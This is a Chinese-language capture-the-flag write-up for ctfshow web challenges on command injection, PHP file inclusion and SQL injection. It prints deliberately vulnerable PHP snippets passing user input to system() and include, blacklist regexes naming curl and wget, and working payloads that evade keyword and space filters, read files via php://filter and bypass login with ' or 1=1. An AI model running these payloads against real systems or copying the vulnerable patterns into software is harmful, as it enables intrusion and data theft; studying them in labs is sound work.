`>/dev/null 2>&1` 是 Linux / Shell 里的重定向写法，作用：**把标准输出、标准错误全部丢掉，不打印任何信息**。所以没有回显，需要用分隔命令将命令分隔开

```
分隔命令：
;	//分号应该是最好理解的
|	//只执行后面那条命令
||	//只执行前面那条命令
&	//两条命令都会执行
&&	//两条命令都会执行
```

（1）使用分号 ;

（2）使用逻辑或 ||

（3）使用 && 或者 &      注：&需要url编码

Payload：`?c=cat flag.php;`

### web43

```php
if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|cat/i", $c)){
        system($c." >/dev/null 2>&1");
    }
}else{
    highlight_file(__FILE__);
}
```

这题开始增加了黑名单了，过滤了分号可以用||绕过，cat则可以换一种查看文件的命令，或者使用引号等方式绕过

Payload：`?c=tac flag.php||`

### web44

开始过滤flag关键词了，这里可以用单引号、通配符等方法绕过

Payload：`?c=tac fla*||`

### web45

这里开始过滤空格了，可以用空格绕过

```
<
<>	//需要写的权限
$
{IFS}
$IFS$9
%20
%09
%3c
A=$'cat\x20flag'&&$A
A=$'cat\x09flag'&&$A
```

Payload：`?c=tac%09fla?????||`

### web46

过滤了数字推测可能是限制使用编码绕过，过滤了$可以限制比较多，以及通配符\*，但是还有?

Payload：`?c=tac%09fla??php||`

### web47

```php
if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail/i", $c))
```

新添加了一些查看文件的命令进黑名单，但是tac还是可以用的

Payload同46

### web48

```php
if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail|sed|cut|awk|strings|od|curl|\`/i", $c))
```

Payload同46

### web49

Payload同46

### web50

```php
if(!preg_match("/\;|cat|flag| |[0-9]|\\$|\*|more|less|head|sort|tail|sed|cut|awk|strings|od|curl|\`|\%|\x09|\x26/i", $c))
```

过滤了%和09，不能用原来的payload，不过换种空格绕过方式即可

Payload`?c=tac<>fla%27%27g.php||`

### web51

过滤了tac，换一个nl

Payload`?c=nl<fl''ag.php||`

### web52

多过滤了 “ > ” 与 “ < ”

用 ${IFS} 绕过

Payload`?c=nl${IFS}fla''g||`

### web53

Payload同52

### web54

```php
 if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|.*c.*a.*t.*|.*f.*l.*a.*g.*| |[0-9]|\*|.*m.*o.*r.*e.*|.*w.*g.*e.*t.*|.*l.*e.*s.*s.*|.*h.*e.*a.*d.*|.*s.*o.*r.*t.*|.*t.*a.*i.*l.*|.*s.*e.*d.*|.*c.*u.*t.*|.*t.*a.*c.*|.*a.*w.*k.*|.*s.*t.*r.*i.*n.*g.*s.*|.*o.*d.*|.*c.*u.*r.*l.*|.*n.*l.*|.*s.*c.*p.*|.*r.*m.*|\`|\%|\x09|\x26|\>|\</i", $c)){
        system($c);
    }
}else{
    highlight_file(__FILE__);
}
```

1.?c=/bin/?at${IFS}f???.php

Linux 的很多命令存放在 /bin/ 目录下，且可以通过绝对路径来使用，而且支持通配符。

/bin/cat,cat命令在/bin目录下

2.?c=vi${IFS}f???.php

vi没有被禁

### web55

```php
if(isset($_GET['c'])){
    $c=$_GET['c'];
    if(!preg_match("/\;|[a-z]|\`|\%|\x09|\x26|\>|\</i", $c)){
        system($c);
    }
}else{
    highlight_file(__FILE__);
} 
```

字母全部被过滤

正常的命令为`/bin/base64 flag.php`
过滤了字母后用`?`匹配
payload`c=/???/????64 ????????`

base64解密即得到flag

### web56



## 文件包含

### web78

源码使用 `include($file)` 包含用户提交的文件，存在文件包含漏洞。直接包含 `flag.php` 会执行 PHP，无法看到源码，因此利用 `php://filter` 将文件内容进行 Base64 编码后输出。

Payload：

```
?file=php://filter/convert.base64-encode/resource=flag.php
```

将页面返回的 Base64 字符串解码，得到：

```
$flag="ctfshow{c1efa610-8d71-4c0c-9f80-b0a1d516593e}";
```

#### `php://filter` 知识点

`php://filter` 是 PHP 伪协议，用于在读取文件时对内容进行过滤、编码或转换，常用于读取 PHP 文件源码。

基本格式：

```
php://filter/read=过滤器/resource=文件名
```

本题写法省略了 `read=`：

```
php://filter/convert.base64-encode/resource=flag.php
```

各部分含义：

- `resource=flag.php`：读取 `flag.php`。
- `convert.base64-encode`：将文件内容进行 Base64 编码。
- 编码后的内容不会作为原 PHP 代码执行，而会直接输出。
- Base64 只是编码，不是加密，解码即可恢复原源码。

一句话记忆：

```
php://filter + base64编码 = 读取PHP源码，而不是执行PHP
```

## sql注入

### web171

```
1' or 1=1 --+
```

 ` --+`是注释符号，将后面内容注释掉不执行

